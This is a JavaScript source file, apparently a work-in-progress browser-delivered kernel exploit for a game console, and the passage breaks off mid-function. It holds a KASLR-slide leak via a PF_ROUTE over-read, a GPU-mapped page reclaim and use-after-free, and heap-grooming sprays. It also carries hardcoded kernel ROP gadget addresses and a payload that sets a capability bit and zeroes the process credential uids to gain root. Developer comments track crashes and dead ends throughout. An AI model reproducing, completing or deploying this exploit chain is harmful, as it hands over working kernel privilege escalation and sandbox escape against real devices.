// FILE-SLAB KERNEL RECLAIM (Phase 3). STATIC BATCH.
// R4: the freed GPU-mapped shm pages return to the container-0 buddy free list (object is sub-2MB,
// so no reservation forms). open()->struct file order-0 slab allocs draw container-0 pages too, so
// they CAN land on a freed page. Prior PAT failures were pure HIT RATE (4 pages vs 16GB pool +
// buddy coalescing). R4 fix: "free many GPU-mapped pages and spray many slabs." Here: 64 freed
// pages + 250 file allocs, GPU-read all 64 pages, scan for file.f_ops (0xffffffff8... at +0x8).
// struct file: f_ops@0x8 (kernel .data = KASLR), f_cred@0x10 (ucred* = cap-62 path).

function u32(x) { return x >>> 0; }
function pm4_type3_header(opcode, count) {
  return u32(((1 & 1) << 1) | ((opcode & 0xff) << 8) | (((count - 1) & 0x3fff) << 16) | ((3 & 3) << 30));
}
function dma_data_header() { return u32((2 << 13) | (1 << 15) | (2 << 25) | (1 << 27) | (1 << 31)); }

const MAP_ANON = MAP_ANONYMOUS;
const SHM_ANON = 0x1;
const SYS_SHM_OPEN = 0x1e2, SYS_MLOCK = 0xcb;
const PROT_RW = 0x1 | 0x2, GPU_R = 0x10, GPU_W = 0x20;

const SZ = 0x40000;        // 16x 16KB pages: free MANY order-0 LIFO-head targets so the pool wins >=1 over the bg thread (ReclaimRace). 0x40000 < 0xF0000 DST->P gap, 1MB buffer spacing => no overlap.
const DMALEN = 0x40000;    // GPU-read all 16 freed pages; locate scans all for the pri=0x104c+cpipe frame
const RECLAIM = 192;       // committed working value. NOTE: fire-groom BATCH1 (pipe+thr_new) hangs at TRIG_PRE pass=2 (64/256 both); CREDGROOM path (no pipe/thr_new) reaches poc_main. Needs BATCH1-hang diagnosis.
// DETECTED pipe rfd: each leak reads the real rfd (store_abs'd ->RFD) and persists it to localStorage('ps5rfd');
// the fire reads it back so the park select()s on the real rfd and the wake write()s the real wfd(=rfd+1). The
// fd number is NOT stable (WebKit's own fd table shifts it: seen 8 and 9), so NEVER hardcode it. Default 9 only
// seeds the very first leak before the real value is known (any pipe-end fd is a valid park target).
const _LS_RFD = (typeof localStorage !== 'undefined' && localStorage) ? localStorage.getItem('ps5rfd') : null;
const PIPEFD = (_LS_RFD && /^\d+$/.test(_LS_RFD)) ? Number(_LS_RFD) : 9;   // park select(PIPEFD); wake write(PIPEFD+1=wfd)
const RFD = 0x600400100n;  // store_abs slot for the pipe read fd (DIAG2 page, unused region)
const FIRE = false;        // LIVE cap-62 fire (sanity-gated)
const WAKETEST = false;    // DEAD END: poc_main ROP (native_sequence/native_call) hard-faults (depth-sensitive JSC capture)
const PIPEPARK = false;     // DIAG: run the pipe-select park on the recon path => validate the wake plumbing (no fire)
const TERMTEST = true;     // FIRE with swarm fixes: dropped SF+0x08 driver-magic corruption + re-park (no thr_exit storm) => should survive w/o hard-lock
const STABLE_RW = false;   // branching approach A (resume at rsp+16) CRASHES (WebProcess OOM): return IS at rsp+16 but resuming the deeper post-warm frame faults (skipped-frame state). Needs approach B (arb-write reset m_status) or C (fresh FontFace). boot.js branching loop stays but inert.
const RWBUILD = false;      // M1 DONE (AF_INET6 OK, fds 5/8). Off for the SWEEP branching test.
let _step_pids = [];       // poc_step scratch
const SYSTEST = false;     // DONE: poc_main syscalls BROKEN (fresh-capture throws NATIVE_RETURN_ADDRESS; forced-slot crashes). R/W must run at boot-loop depth.
const SFREAD = false;      // ROOT fire: cap62/root write BODY active (zeroes cr_uid+cr_ruid); proof via getuid store_abs -> DIAG (SFREAD read-proof off).
const IMOGROW = false;     // imo_grow double-free v1 (go/no-go): does the WebKit sandbox allow AF_INET socket + IP_ADD_MEMBERSHIP (multicast membership)? fd>=0 && joins==0 => the imo_grow partial-realloc double-free path is reachable. Skips the FLOODREAD batch entirely (static pass-2 batch, read from RESULT_OFF like RWBUILD).
const IMO_NJOIN = 32;      // v2a: 31 joins fill num to max=31, the 32nd distinct join triggers imo_grow(31->63). No groom => expect grow#32 rc=0 (clean). v2b adds the zone groom to force grow#32 => ETOOMANYREFS=0x3b (dangling 256-chunk).
const IMO_GROOM = true;    // v2b: pin core 11 + drain the 2048 size-class (held 2040B IPV6_RTHDR sprays) before the joins, so imo_grow's mfilters realloc(1512,M_NOWAIT)=>2048-zone FAILS => grow#32 ETOOMANYREFS=0x3b (OLD 256-chunk dangling). false => v2a clean baseline.
const IMO_DRAIN = 64;      // # held 2040B-IPV6_RTHDR sockets draining the 2048 free list (fd/ROP budget bound). Tune up if grow#32 stays 0 (2048 refilled from a fresh slab => also need a page starve).
// v3 starve (swarm 2026-12-17): mlock is VM_ALLOC_NORMAL and floors at v_free_reserved; the 2048 slab is VM_ALLOC_SYSTEM
// and lives in the reserve band BELOW that (proven: mlock 64/128MB both no-op). So: (1) mlock-FLOOR drops NORMAL to
// v_free_reserved + strips the pagedaemon; (2) IMO_STUFF crosses the ~7MB SYSTEM gap with wired mbuf clusters (same
// default-container SYSTEM allocf as the 2048 zone) via TCP-loopback socket-buffer stuffing.
const IMO_STARVE = false;  // mlock-FLOOR (NORMAL). Phase A keeps it off to validate the stuff primitive alone. Enable WITH IMO_STUFF for the real starve.
const IMO_MEASURE = false;  // feasibility gate (DONE): measured partition_free > 1GB while WebProcess vmspace caps mlock at ~1GB => firing realloc#2 is blocked unless partition_free < ~1.01GB. See finding doc. Re-enable to re-measure.
const IMO_HOG_VA = 0xd00000000n, IMO_HOG_SZ = 0x40000000n;   // per-region 1GB (single mmap caps ~1GB; use IMO_MEASURE_REGIONS)
const IMO_MEASURE_REGIONS = 3;                               // 3x 1GB mmap regions (single mmap caps ~1GB)
const IMO_MLOCK_CHUNKS = 24, IMO_MLOCK_CH = 0x8000000n;      // REGIONS*8 x 128MB = up to 3GB flooring window
const IMO_STUFF = false;   // v3: TCP-loopback self-connect socket-buffer stuffing => wired SYSTEM mbuf clusters cross the SYSTEM reserve band. OFF: the big write hangs (buffer clamped <1MB, non-block not honored); re-enable once the gap/buffer path is resolved (see finding doc).
const IMO_STUFF_PAIRS = 1; // Phase A: 1 pair to validate the primitive (accept fd >=0, write ~6MB). Scale up (ceil(gap/6MB)) once floored.
const IMO_STUFF_STEP = 6;  // bisect: 1=listen 2=+connect 3=+nanosleep 4=+accept 5=+SRC-mmap(no write) 6=+write(full)
const IMO_STUFF_MB = 6;    // MB per socket buffer (sb_max cap) ~ 384 wired SYSTEM pages/pair
const IMO_PORT = 23456;    // base loopback TCP port (pair p binds IMO_PORT+p)
const IMO_STUFF_SRC = 0xc00000000n;   // src VA for the stream write (anon, zero-fill)
let IMO_STUFF_BASE = -1;   // call index of the first stuff call, for poc_main diagnostics
let IMO_SNDVAL_OFF = -1;   // stage offset where getsockopt writes connfd's effective SO_SNDBUF
let IMO_READ_BASE = 1;     // call index of the join socket in the pass-2 batch (getpid=0). IMO_GROOM prepends groom calls and shifts this; poc_main reads join results relative to it.
let IMO_DRAIN0_IDX = -1, IMO_LOCK_IDX = -1;   // tracked call indices of the first drain setsockopt and the mlock, for poc_main diagnostics
const MINBODY = false;     // off: running NOHIJACK reliability grind (see below).
const RESUMEONLY = false;  // off: test MINBODY (clobber-restore path). Swarm converged: crash suspect = [S+0x50]/[S+0x58] VALUES. Check restore (xN) count.
const REJOINEX = false;     // WallA REJOIN-EXACT survival test: ABSOLUTE re-park (no rsp-relative G_LEARAX; K-drift-proof). NO ucred write. SURVIVE => Wall A passable.
const NOHIJACK = false;    // off: MINPOST needs the literal-C pivot ENTRY (planted at [ROFF] by poc_run2).
const CLOBTEST = false;    // (6-cell junk SURVIVED => body-exec + instance-mismatched r12 is the crash; see checkpoint)
// POST-UNLOCK HIJACK (AltExec #1, 2026-12-17): the mi_switch-window body crashes because it runs IF=0 + tdq-spinlock
// held. FIX: leave [S+0x30]=0x80e472c7 (natural unwind survives through thread_unlock 0x80e4715e which releases the
// spinlock + restores IF), and instead hijack the RA cell that _sleep's ret @0x80e47170 pops = 0x8094c6a2 (seltdwait's
// return after `call _sleep` @0x8094c69d). That runs POST-unlock (IF=1, no lock) => ordinary kernel ctx, body safe.
const POSTUNLOCK = false;  // #1 full: plant pivot at [ROFF]=0x8094c6a2 RA (not [S+0x30]); elevation + clean-return to seltdwait.
const MINPOST = false;     // #1 concept test: POSTUNLOCK + clean-return ONLY (NO elevation). SURVIVE => post-unlock hijack works.
const NULLBODY = false;    // off (upper-frame GPU-write unreliable; see checkpoint). Next: cred-zone cross-cache (history://CredXCache).-
const NOWAKE = false;      // (dry-run via FORCELEAK leak-only measure instead: NOWAKE still PLANTS a stale ROP into a live frame => teardown-wake panic)
const SFWRITES = false;    // gate the securityFlags(debug) writes in the root body; off => isolate cap62+authid+root(getuid=0)+RE-PARK survival first
const CAP62_ON = true;     // set cap-62 bit in-kernel
const CAP62_VERIFY = false; // sc587/sc636 verify path off (user-confirmed cap-62; focus on clean resume)
const SC587_ON = false;
const SC587_PROBE = false;
const SELFREAD = false;     // push-store self-read retired; clean resume proven by WebProcess survival
// SELF-HEALING slide via localStorage (it SURVIVES the Circle->Cross re-entry a fresh heap needs; sessionStorage
// does NOT). No stored slide => SLIDE=0n => LEAK pass (spray+GPU-read, NO plant/wake) that stores the freshly-
// leaked slide; next load reads it => FIRE. CLEANUP: poc_run clears localStorage the instant a fire is actually
// attempted (good calibration), so a hard-lock can never leave a stale slide to re-fire after a reboot - every
// fire is preceded by a fresh same-boot leak. (full static RA = 0xffffffff80e32b24)
const FORCELEAK = true;    // SAFE after REJOIN-EXACT crash: re-leak (stale slide would panic).
if (FORCELEAK) { try { if (typeof localStorage !== 'undefined' && localStorage) localStorage.removeItem('ps5slide'); } catch (e) {} }
const _LS = (!FORCELEAK && typeof localStorage !== 'undefined' && localStorage) ? localStorage.getItem('ps5slide') : null;
const SLIDE_HARDCODE = 0n;                // 0 => use F12-via-localStorage (reboot-safe: FORCELEAK=true refreshes K)
const SLIDE = SLIDE_HARDCODE !== 0n ? SLIDE_HARDCODE : (_LS ? BigInt(_LS) : 0n);  // nonzero => FIRE with this (same-boot) slide
const PCBLAND = false;     // FloodWrite Phase-1 (read-only): park thr_new threads in pipe_read => cpu_switch spills rbx=rpipe into the PCB on the flood-landing kstack; scan frame for PCB signature
const FLOODREAD = false;   // FloodWrite addressable READ milestone (keystone): fake pipe_buffer{buffer=CHOSEN_VA}->close(wfd)->parked read copyouts CHOSEN_VA to RDBUF
const PCBWRITE = false;    // FloodWrite Phase-2a (write path unsolved: set_attr flip=DMA_WRITE_MISS, DUALMAP breaks landing): GPU-write a SENTINEL to the UNUSED kstack (frame 0x1000, below sleep rsp) + read back => validate arbitrary-offset GPU-write (no thread-behavior change, safe)
const DOFIRE = SLIDE !== 0n && !PCBLAND;   // PCBLAND = read-only recon: never flip GPU_W, never fire (even if a slide is banked)
const G_STI = 0xffffffff804664f1n;  // sti ; ret   (running = +SLIDE)
const G_SPIN = 0xffffffff8046380an; // jmp self (eb fe) => preemptible spin once IF is restored
// Approach-A cap-62 + lock-teardown gadgets (static VA; running = +SLIDE). From TermFix/finding-cap62-rop.md.
const G0 = 0xffffffff804a59c3n;     // mov rax,r15 ; pop rbx,r12,r14,r15,rbp ; ret  (rax=TD; reloads r15 from [S+0x50])
const GPC = 0xffffffff804993ban;    // pop rcx ; ret
const GADD = 0xffffffff80b67b0dn;   // add rax,rcx ; ret
const GDEREF = 0xffffffff8063310fn; // mov rax,[rax] ; ret
const GOR = 0xffffffff80a19154n;    // or qword [rax],rcx ; ret
const GZ = 0xffffffff80535efcn;     // mov dword [rax],0 ; ret  (rax unchanged)
const GST = 0xffffffff8058ea87n;    // mov qword [rax+0x60],rcx ; ret
// GSAVE / STORE_DW removed (ClobberRestoreImpl 2026-12-14): the td_oncpu=NOCPU landmine fix they implemented was REFUTED (WakeupIpiTiming: cpu_switch tail restores td_oncpu:=curcpu before the hijack ret; the only td_oncpu->IPI consumer guards NOCPU). Phases A/B/B2 deleted from the ROOT body.
const GRSI = 0xffffffff80af3ad4n;   // mov rax,rsi ; ret  (restore rax=TD; survives all RMW gadgets)
const GPUSH = 0xffffffff80d664ben;  // push rax ; add rsp,0x18 ; pop rbx,r14,r15,rbp ; ret  (rsp-relative store of rax=caps)
// --- clean-resume pivot gadgets (CleanResume RE; resume into kernel _sleep @0x80e4710c = its own mtx_unlock+IF restore) ---
const G_LEARAX = 0xffffffff80459440n; // lea rax,[rsp+8] ; ret        (rsp-relative base, no baked VA)
const BODY0 = G_LEARAX; // active body's FIRST cell (unslid): BOTH MINBODY clean-resume AND the ROOT body now start with G_LEARAX (ROOT no longer uses G0; r15!=TD at the hijack ret). MUST match BODY[0] or the plant check false-negatives.
const G_PIVOT  = 0xffffffff804586c9n; // lea rsp,[rsi+0x30] ; ret     (down-pivot into scratch C)
const G_POPRSP = 0xffffffff8049974an; // pop rsp ; ret  (literal-C pivot: rsp<-[S+0x38]=C, leaves [S+0x50]/[S+0x58] PRISTINE)
const G_RAX2RBP = 0xffffffff804bbaf6n;// push rax ; pop rbp ; ret     (rbp = resume rsp = S+0x78)
const G_RESUME = 0xffffffff80a86882n; // mov rsp,rbp ; pop rbp ; ret -> [S+0x80]=0x80e4710c (kernel clean teardown)
const G_POPRAX = 0xffffffff80498da9n; // pop rax ; ret                (eax=0 normal-wake return value)
const G_RAXRCX = 0xffffffff81ef4d7dn; // push rax ; pop rcx ; ret     (move a GDEREF'd value into rcx for GST exfil)
const MOV_RAX_RSI = 0xffffffff80af3ad4n; // mov rax,rsi ; ret          (recover a G0-safe stashed addr after G0 clobbers rax)
// RE-PARK disposal (dispose of the hijacked sacrificial thread via _sleep-forever instead of clean-resume):
const POP_RDI = 0xffffffff806c0511n; // pop rdi ; ret
const POP_RSI = 0xffffffff80534been; // pop rsi ; ret
const POP_RDX = 0xffffffff807ee887n; // pop rdx ; ret
const POP_R8  = 0xffffffff80db71fdn; // pop r8 ; ret
const SLEEP   = 0xffffffff80e322f0n; // _sleep(ident,lock,pri,wmesg,sbt,pr,flags) — re-park forever when sbt=0,pri=0(no PCATCH)
const SLEEP_WMESG = 0xffffffff80e3231an; // display-only wmesg; .text zero byte INSIDE _sleep (delta-0, 14.00-safe). _sleep never derefs it on this path (SleepArgCheck); old 0x814cebe3 was a 14.22 .rodata VA (wrong for 14.00)
const SLEEP_IDENT = 0xffffffff80e322f0n; // unique kptr never passed to wakeup() => thread sleeps forever
const WRITEPATH = false;    // VALIDATED GPU-write (finding-gpuw-reclaim-conflict): set_attr-flip write to P+WOFF lands on reclaimed kstack (recover kstack kernel addr from rbp self-ptr)
const VGPUW = false;       // P GPU_R-only + CPU-write => COW unwires => page frees pool-0 => kstack reclaims
const DUALMAP = false;     // no 2nd mapping (DUALMAP=true BREAKS the FloodWrite kstack landing)
const LATEGPUW = true;     // ESCAPE: add GPU_W via a SEPARATE mprotect AFTER reclaim => attr-only (gvmsw_set_attr),
                           // stale PTE preserved + writable, page stays freed/reclaimed (finding-gpuw-taint-mechanism)
// PROVEN GPU-mappable layout (Phase 1/2): 0x600xxxxxx, 1MB apart (fits SZ=0x10000).
const CMD = 0x600000000n, DST = 0x600010000n, P = 0x600100000n, FILL = 0x600200000n, DIAG = 0x600300000n;
const DIAG2 = 0x600400000n;  // thr_new return code capture
const WBUF = 0x600500000n;   // GPU-mapped source for the DMA-WRITE sentinel
const CMDW = 0x600600000n;   // separate IB/packet buffer for the write submit (avoid clobber)
const VICTIM2 = 0x600700000n; // 2nd mapping of the shm (GPU_W) for the dual-map write primitive
const CMDW2 = 0x600800000n;  // (unused; kept for mmap layout stability)
const RDBUF = 0x600c00000n;  // FLOODREAD: CPU+GPU-mapped copyout landing for the parked read() (JS-readable across passes)
let loc_floodread = null;    // FLOODREAD DIAG: poc_run2 exposes the located frame (Foff/fakeKVA) so poc_main can check if WRITE A/B landed
const GAUTH = 0x600900000n;  // sc587 get_authinfo result buffer (>=136 bytes); buf[1]@+8 = cap bits 60-62
const TSBUF = 0x600a00000n;  // timespec for post-wake nanosleep (let the woken ROP land cap-62)
const RTREPLY = 0x600b00000n; // F12 PF_ROUTE RTM_GET reply buffer (recvfrom dst; poc_main reads r15 for the slide)
// F12 deterministic KASLR-slide leak (PF_ROUTE RTM_GET over-read in rt_msg2; no reclaim). r15 leaks
// &__stack_chk_guard+slide at reply[author+0xa8] => slide = that - GUARD_UNSLID.
const AF_ROUTE = 17, SOCK_RAW_L = 3, RTM_VERSION = 5, RTM_GET = 4;
const RTA_DST_F = 0x1, RTA_GENMASK_F = 0x8, RTA_AUTHOR_F = 0x40, RTM_HDR_F = 0x98;
const SO_USELOOPBACK = 0x40, MSG_DONTWAIT_F = 0x80, SOL_SOCKET_F = 0xffff, AF_INET_F = 2, AF_INET6_F = 28;
const SYS_RECVFROM = 0x1d;
const SYS_FORK = 0x2;       // fork() — Groom B feasibility gate (sandbox likely blocks it)
const GUARD_UNSLID = 0xffffffff83b5fa20n; // 14.00 &__stack_chk_guard, re-derived on-console (r15 - frame_slide); 14.22 ELF has it at 0x83b5c310 (moved +0x3710 on 14.00 - the unproven-RVA-shift warning, now measured)
const WOFF = 0x34b8n;        // page3 +0x4b8: the cpu_switch-return saved-RIP (0x8c45f414) => RIP control on wake
const WSENT = 0xcafebabedeadbeefn;
const PAT = 0x4141414141414141n;
// Per-reclaim PRISTINE-RESTORE placeholders (ClobberRestoreImpl): baked as the GST source (rcx) immediates in the
// clean-resume tail. poc_run2 scans the WBUF body region for these magics and overwrites them with the real
// saved rbx/r12 (DST[0x3508]/[0x3510]) read from THIS reclaim's GPU-read frame, before the GPU plant copies WBUF
// onto the kstack. They are RAW values (never +SLIDE). Chosen to never collide with gadget VAs (0xffffffff8..) or deltas.
const SP50_MAGIC = 0x5050505050505050n;  // placeholder for pristine rbx => [S+0x50]
const SP58_MAGIC = 0x5858585858585858n;  // placeholder for pristine r12 => [S+0x58]
const SPB8M1_MAGIC = 0xB8B8B8B8B8B8B8B8n;  // placeholder for [S+0xb8]_VA-0x60 (MINPOST/POSTUNLOCK dead-selfd sentinel plant addr)
const C_MAGIC = 0xC0C0C0C0C0C0C0C0n;      // placeholder for the per-fire body kstack VA C=S-0x400 (poc_run2 patches it: S=DST[0x34e0]-0x78 [K=0x78, FrameK1/K2 convergent], C=S-0x400)
// REJOIN-EXACT (WallA_Mechanism): absolute (K-drift-proof) re-park magics. poc_run2 patches from the leaked S_VA.
const AX30_MAGIC = 0xA030A030A030A030n;   // -> S_VA-0x30 (GST writes [rax+0x60]=*(S+0x30)=0x80e472c7, absolute)
const RSP30_MAGIC = 0xA330A330A330A330n;  // -> S_VA+0x30 (G_POPRSP target => rsp=S+0x30 => ret [S+0x30] natural)
// POSTUNLOCK (#1): seltdwait's return addr after `call _sleep` @0x8094c69d; _sleep's ret @0x80e47170 (post thread_unlock) pops it.
const RA_SELTDWAIT = 0xffffffff8094c6a2n;  // scan DST for (RA_SELTDWAIT+slide) => ROFF (its dump offset); the hijack cell.
const ROFF_MAGIC = 0xB0B0B0B0B0B0B0B0n;    // placeholder for ROFF_VA = kstack VA of the hijacked RA cell (poc_run2 patches = S-0x34b8+ROFF)
const ROFFM1_MAGIC = 0xB1B1B1B1B1B1B1B1n;  // placeholder for ROFF_VA-0x60 (GST writes [rax+0x60] => restores *(ROFF_VA)=0x8094c6a2)
// StableEpilogue 2026-12-17 (spec §2): per-fire placeholders for the 11-qword window restore + clean resume at 0x80e32b24.
// poc_run2 reads the pristine window originals from THIS reclaim's pre-plant GPU-read frame (DST[0x34e8..0x3538]) and the
// frame base S, then overwrites these magics in the WBUF body BEFORE the GPU plant copies WBUF->C. All RAW (never +SLIDE).
const SVA_MAGIC = 0x5A5A5A5A5A5A5A5An;      // -> S_VA (resume: pop rsp<-S; ret pops PRISTINE [S]=0x80e32b24+slide => rsp=S+8)
const SVA_M30_MAGIC = 0x5A305A305A305A30n;  // -> S_VA-0x30 (11-qword restore base; GST writes [rax+0x60], rax walks +8)
const SAVED_BASE = 0x5AED000000000000n;     // SAVEDk = (SAVED_BASE | k) -> DST[0x34e8 + 8*k] = pristine [S+0x30+8*k], k=0..10 inclusive
// CRED CROSS-CACHE (read-only measurement, CredXCache Groom A): drain the shared 512 malloc bucket, GPU-free the
// aliased 16KB frame, then ONE setuid(getuid()) -> crcopysafe -> malloc(360) -> fresh 512 slab carved from the freed
// frame => a live ucred lands at a 512-aligned frame slot. GPU-READ + scan for {cr_ref==1, cr_uid==uid, kptrs}. No writes.
const CREDGROOM = false;    // off: REJOIN-EXACT armed. (Groom A lost frame to TLS/mbuf noise.)
const CRED_DRAIN = 128;     // # held IPV6_RTHDR(392B => 512-bucket, M_IP6OPT) sockets to empty the 512 per-CPU cache (ROP_LIMIT caps ~160 pairs)
const SKIP_THRNEW = false; // DIAG: skip the thr_new kstack spray (isolate the BATCH1 pass-2 hang: thr_new vs pipe)
const SKIP_PIPE = false;   // DIAG: skip the pipe() creation (isolate the BATCH1 pass-2 hang)
const FORKTEST = false;    // ANSWERED: fork rc=-1 EPERM => BLOCKED in WebProcess sandbox => Groom B via fork INFEASIBLE.
// PIPE cross-cache (ObjWrite): spray pipe()s to land a pipe-zone slab (25 struct pipe / 16KB page) on the GPU frame;
// GPU-corrupt struct pipe buffer-ptr @+0x10 (+cnt/in/out/size) => read/write(fd) = arbitrary kernel R/W (no fptr, no H5).
const PIPEGROOM = false;   // pipe cross-cache landing measurement (DEAD: struct never flood-lands, outcompeted 25:1)
const PIPE_DRAIN = 100;    // # pipe() calls BEFORE the free to empty the pipe-zone per-CPU cache (so post-free pipes grab FRESH slabs)
const PIPE_SPRAY = 260;    // # pipe() AFTER the free: early ones carve our frame, the long tail EVICTS their hot cache lines to RAM so the GPU non-snooping read sees them (coherence)
const THRASH = 0x900000000n; // cache-thrash VA (mmap+mlock 32MB) to flush freshly-written pipe-struct cache lines to RAM (GPU non-snooping coherence)

function poc_run() {
  // reuse-c1 step-loop validation: pass-2 does ONLY the getpid pivot (calls=[getpid]); the step loop (poc_step)
  // drives the actual repeatable-syscall R/W test. Skips the leak/fire plan entirely for a clean isolate.
  if (STABLE_RW) return null;
  // GRIND MODE: re-park makes a miss SAFE (no hard-lock), and the SELFHEAL guard already warns on a stale slide,
  // so DON'T clear the slide on fire => it persists across Circle->Cross re-entries => every press is a fresh-heap
  // FIRE attempt (no re-leak needed). On reboot the slide mismatches => guard warns (stale fire is safe anyway).
  // if (DOFIRE) { try { localStorage.removeItem('ps5slide'); } catch (e) {} }  // disabled for grind
  const t = native_context.targets;
  const sc = (id, args, extra) => Object.assign({ rax: id, address: t.syscall_wrapper, args: args }, extra || {});
  const st = (addr, val) => ({ rax: val, address: t.store_rax, args: [addr] });

  // MILESTONE 1 (RWBUILD): prove multi-syscall static batches + AF_INET6 + the pktopts path.
  // A static batch can't consume a prior call's rax within the SAME batch (the lone {socket:true}
  // fd-forward reaches only ONE dependent, and setsockopt needs TWO distinct fds), so Milestone 1
  // batches ONLY the two socket() calls. build_call_sequence stores each rax at RESULT_OFF + i*8
  // (getpid=0, M=1, S=2); poc_main reads+beacons both fds. setsockopt(IPROTO_IPV6=41, IPV6_PKTINFO=46)
  // is Milestone 1b: a SECOND load that bakes these now-known fds as literal rdi immediates. buf is
  // prepped+zeroed here to document the 1b setsockopt argument (20 bytes = struct in6_pktinfo).
  if (RWBUILD) {
    const buf = malloc(20); write64(buf, 0n); write64(buf + 8, 0n); write32(buf + 16, 0); void buf;
    return [
      sc(SYSCALL.socket, [28, 2, 0]),   // AF_INET6=28, SOCK_DGRAM=2, 0 -> M fd (RESULT_OFF+8)
      sc(SYSCALL.socket, [28, 2, 0]),   // AF_INET6=28, SOCK_DGRAM=2, 0 -> S fd (RESULT_OFF+16)
    ];
  }

  if (IMOGROW) {
    // imo_grow v1 reachability probe (static pass-2 batch; proven RWBUILD/forward mechanism). One AF_INET DGRAM
    // socket, then IMO_NJOIN IP_ADD_MEMBERSHIP joins to distinct 239.1.1.x groups. The socket fd is fanned into
    // every setsockopt arg0 via multi-target forward (same as the F12 PF_ROUTE leak). Each rax lands at
    // RESULT_OFF + i*8 (getpid=0, socket=1, setsockopt_i=2+i); poc_main reads+beacons them. Skips FLOODREAD.
    if (IMO_MEASURE) {
      // Multi-region flooring feasibility test (WebProcess caps single mmap ~1GB; partition_free > 1GB). mmap
      // IMO_MEASURE_REGIONS x 1GB anon regions, then mlock 128MB chunks across ALL of them until ENOMEM (= free hit
      // v_free_reserved; FLOOR reached), then munmap all to restore free so poc_main can beacon. mmap rc's reveal the
      // vmspace cap; first ENOMEM * 128MB = partition_free - v_free_reserved. If the probe never beacons => flooring
      // the shared partition crashed the OS (infeasible). IMO_MLOCK_CHUNKS = REGIONS*8.
      const mb = [];
      for (let r = 0; r < IMO_MEASURE_REGIONS; r++)
        mb.push(sc(SYSCALL.mmap, [IMO_HOG_VA + BigInt(r) * 0x40000000n, 0x40000000n, PROT_RW, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
      IMO_LOCK_IDX = 1 + mb.length;   // getpid=call0, mmaps=call1..REGIONS, mlock_i = call(1+REGIONS+i)
      for (let r = 0; r < IMO_MEASURE_REGIONS; r++)
        for (let i = 0; i < 8; i++)
          mb.push(sc(SYS_MLOCK, [IMO_HOG_VA + BigInt(r) * 0x40000000n + BigInt(i) * 0x8000000n, 0x8000000n]));
      for (let r = 0; r < IMO_MEASURE_REGIONS; r++)
        mb.push(sc(SYSCALL.munmap, [IMO_HOG_VA + BigInt(r) * 0x40000000n, 0x40000000n]));
      return mb;
    }
    const pre = [];
    if (IMO_GROOM) {
      // pin TID to core 11 (in the WebProcess cpuset {9,11,13,14,15}) so the drain + imo_grow share ONE per-CPU 2048 cache
      const pm = malloc(16); write64(pm, 1n << 11n); write64(pm + 8, 0n);
      pre.push(sc(SYSCALL.cpuset_setaffinity, [3, 1, -1, 16, pm]));   // CPU_LEVEL_WHICH=3, CPU_WHICH_TID=1 -> call 1 = pin
      // drain the 2048 size-class: IMO_DRAIN held AF_INET6 sockets each carrying one 2040B IPV6_RTHDR (max type-0
      // rthdr, (254+1)*8 = 2040 => 2048-bucket, the size class mfilters' malloc(1512) draws from). One shared rbuf.
      const rbuf2k = malloc(2040);
      for (let o = 0; o < 2040; o += 8) write64(rbuf2k + o, 0n);
      write8(rbuf2k + 1, 0xfe);   // ip6r0_len = 254 => (254+1)*8 = 2040 bytes
      write8(rbuf2k + 2, 0x00);   // ip6r0_type = 0
      write8(rbuf2k + 3, 0x7f);   // ip6r0_segleft = 127 (<= nsegs=127)
      for (let i = 0; i < IMO_DRAIN; i++) {
        if (i === 0) IMO_DRAIN0_IDX = pre.length + 2;   // first drain setsockopt (dso, pushed 2nd) call index
        const dso = sc(SYSCALL.setsockopt, [0, 41, 51, rbuf2k, 2040]);                   // IPPROTO_IPV6=41, IPV6_RTHDR=51
        const dsk = sc(SYSCALL.socket, [28, 2, 0], { forward: [{ to: dso, arg: 0 }] });  // AF_INET6, held open (no close)
        pre.push(dsk, dso);
      }
      if (IMO_STARVE) {
        // mlock-FLOOR: wire pageable memory in 64MB chunks until ENOMEM => free bottoms at v_free_reserved (NORMAL
        // floor) + strips the pagedaemon. NORMAL class: cannot cross the SYSTEM reserve alone (that is IMO_STUFF's job).
        pre.push(sc(SYSCALL.mmap, [IMO_HOG_VA, IMO_HOG_SZ, PROT_RW, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
        IMO_LOCK_IDX = 1 + pre.length;   // first mlock chunk call index (last chunk's rc tells where NORMAL floored)
        for (let i = 0; i < IMO_MLOCK_CHUNKS; i++) {
          pre.push(sc(SYS_MLOCK, [IMO_HOG_VA + BigInt(i) * IMO_MLOCK_CH, IMO_MLOCK_CH]));
        }
      }
      if (IMO_STUFF) {
        // Cross the SYSTEM reserve band with wired mbuf clusters (same default-container VM_ALLOC_SYSTEM allocf as
        // the 2048 malloc zone). Per pair: TCP loopback self-connect (non-blocking listen so accept never hangs;
        // blocking connect completes the loopback handshake, queuing the conn), then one big stream write fills the
        // acceptfd rcvbuf. All fds are rax-forwardable. src is anon zero-fill.
        if (IMO_STUFF_STEP >= 5) pre.push(sc(SYSCALL.mmap, [IMO_STUFF_SRC, BigInt(IMO_STUFF_MB) * 0x100000n, PROT_RW, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
        const bufsz = malloc(4); write32(bufsz, IMO_STUFF_MB * 0x100000);
        const one = malloc(4); write32(one, 1);
        const ts = malloc(16); write64(ts, 0n); write64(ts + 8, 60000000n);   // 60ms: let the loopback TCP handshake complete
        // unclamp the per-process socket-buffer limit so SO_SNDBUF can hold a dense (~5MB) write (buffers were <1MB)
        if (IMO_STUFF_STEP >= 6) { const rl = malloc(16); write64(rl, 0x4000000n); write64(rl + 8, 0x4000000n); pre.push(sc(0xc3, [9, rl])); }   // setrlimit(RLIMIT_SBSIZE=9, {64MB,64MB})
        IMO_STUFF_BASE = 1 + pre.length;   // call index of pair 0's listen socket
        for (let p = 0; p < IMO_STUFF_PAIRS; p++) {
          const port = IMO_PORT + p;
          const sa = malloc(16);
          write8(sa + 0, 16); write8(sa + 1, 2); write8(sa + 2, (port >> 8) & 0xff); write8(sa + 3, port & 0xff);
          write32(sa + 4, 0x0100007f); write32(sa + 8, 0); write32(sa + 12, 0);          // 127.0.0.1:port
          // IMO_STUFF_STEP bisects the hang: 1=listen-only, 2=+connect, 3=+nanosleep, 4=+accept, 5=+write.
          const lsk = sc(SYSCALL.socket, [2, 1 | 0x20000000, 0]);                        // AF_INET, SOCK_STREAM|SOCK_NONBLOCK (listen)
          const lre = sc(SYSCALL.setsockopt, [0, 0xffff, 4, one, 4]);                    // SO_REUSEADDR
          const lbi = sc(SYSCALL.bind, [0, sa, 16]);
          const lli = sc(SYSCALL.listen, [0, 1]);
